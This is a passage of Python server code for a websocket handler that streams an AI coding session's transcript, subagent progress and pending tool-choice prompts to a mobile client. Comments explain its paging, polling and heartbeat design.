                "offset": first,
                "total": total,
                "truncated": first > 0,
                # Index of every message the human typed, across the WHOLE
                # transcript — not just the tail above. The mobile jump rail is
                # built from this: indexing only the shipped window meant a
                # busy session (this one runs ~80 events per turn, so 400
                # events ≈ 5 turns) silently dropped most of the user's
                # messages from the rail, while the first dot still sat at the
                # top as if it were the start of the conversation.
                #
                # `i` is an index into the same array `offset` addresses, so
                # the client can tell loaded from not-yet-loaded and page back
                # to reach one. Text is a snippet for the tap preview only.
                "nodes": _user_message_index(events),
                # The picker the session is blocked on, straight from the
                # PreToolUse hook. NOT derived from `events`: an unanswered
                # tool_use is only in the transcript once claude has flushed
                # it, and a stalled flush left mobile with a session it knew
                # was blocked and no options to show for 40 minutes.
                "pending_choice": (
                    None if subagent_id else getattr(row, "pending_choice", None)
                ),
            })
        except Exception as e:
            if _client_gone(e):
                log.debug("session ws history send skipped for %s (client gone): %r", sid, e)
            else:
                log.exception("session ws send failed for %s (history)", sid)

    # Live tail resumes exactly after the snapshot — no re-parse, no gap.
    tail = JsonlFastTail(path=path, on_event=on_event, poll_interval_sec=0.2)
    await tail.start(replay_from_start=False, start_offset=parsed_offset)

    # What the session's subagents are doing right now. Nothing about a running
    # subagent reaches this transcript — its tool_result was filed the instant
    # it was LAUNCHED — so without this a 40-minute agent is a card that has
    # already reported success and then goes quiet.
    #
    # Started unconditionally rather than gated on the directory existing: an
    # agent can be launched while the client is attached, and the cost of being
    # wrong is one failing scandir every 2s. A tick with nothing new sends
    # nothing at all.
    async def _on_subagents(state: dict[str, dict[str, Any]]) -> None:
        async with send_lock:
            try:
                await ws.send_json({"type": "subagent_progress", "agents": state})
            except Exception as e:
                if not _client_gone(e):
                    log.exception("subagent progress send failed for %s", sid)

    progress: SubagentProgressPoller | None = None
    if not subagent_id:
        # `subagents/` is cumulative for the life of the transcript, and one
        # transcript outlives many claude processes: this session's JSONL was
        # shared by ten CSM rows, nine already exited. A subagent is an
        # in-process child, so anything last written before THIS row started
        # belongs to a process that is gone. Without it, an agent killed
        # mid-tool-call spins on the phone forever — its tail has an
        # unanswered tool_use, which no quiet period may overrule.
        started = getattr(row, "started_at", None)
        alive_since = (
            started.replace(tzinfo=started.tzinfo or UTC).timestamp()
            if started is not None
            else None
        )
        progress = SubagentProgressPoller(
            subagents_dir(path), _on_subagents, alive_since=alive_since
        )
        await progress.start()

    # The picker can appear while the client is already attached, and it is
    # written by the hook rather than the transcript, so the tail above will
    # never see it. Poll the row and push on change. The client's own
    # heartbeat is 25s, which is far too long to sit in front of a question
    # whose buttons have not appeared yet.
    async def _watch_pending_choice() -> None:
        last = getattr(row, "pending_choice", None)
        while True:
            await asyncio.sleep(1.5)
            try:
                fresh = await mgr.get_session(sid)
            except Exception:
                continue
            if fresh is None:
                return
            current = getattr(fresh, "pending_choice", None)
            if current == last:
                continue
            last = current
            async with send_lock:
                try:
                    await ws.send_json({
                        "type": "pending_choice",
                        "pending_choice": current,
                        "status": fresh.status.value,
                    })
                except Exception as e:
                    if not _client_gone(e):
                        log.exception("pending_choice push failed for %s", sid)
                    return

    # Same reason the frame above is suppressed: nothing in a subagent view can
    # answer a picker, so polling the row for one is pure tunnel traffic.
    choice_watcher = (
        None if subagent_id else asyncio.create_task(_watch_pending_choice())
    )

    try:
        while True:
            msg = await ws.receive_text()
            # App-level heartbeat: the mobile client pings so it can detect a
            # silently-dead socket (readyState stuck OPEN over a stalled SSH
            # tunnel). Reply so its staleness watchdog stays fed.
            if msg == "ping":
                async with send_lock:
                    try:
                        await ws.send_json({"type": "pong"})
                    except Exception:
                        break
                continue
            # Lazy older-history page request from the client on scroll-to-top.
            if msg.startswith("{"):
                try:
                    req = json.loads(msg)
                except (ValueError, TypeError):
                    continue
                if isinstance(req, dict) and req.get("type") == "load_history":
                    before = req.get("before")
                    if not isinstance(before, int):
                        before = first
                    before = max(0, min(before, total))
                    lo = max(0, before - HISTORY_PAGE)
                    if lo < before:
                        async with send_lock:
                            try:
                                await ws.send_json({
                                    "type": "history_page",
                                    "events": events[lo:before],
                                    "offset": lo,
                                })
                            except Exception:
                                break
    except WebSocketDisconnect:
        pass
    except Exception:
        log.exception("session ws receive failed for %s", sid)
    finally:
        if choice_watcher is not None:
            choice_watcher.cancel()
        if progress is not None:
            await progress.stop()
        await tail.stop()
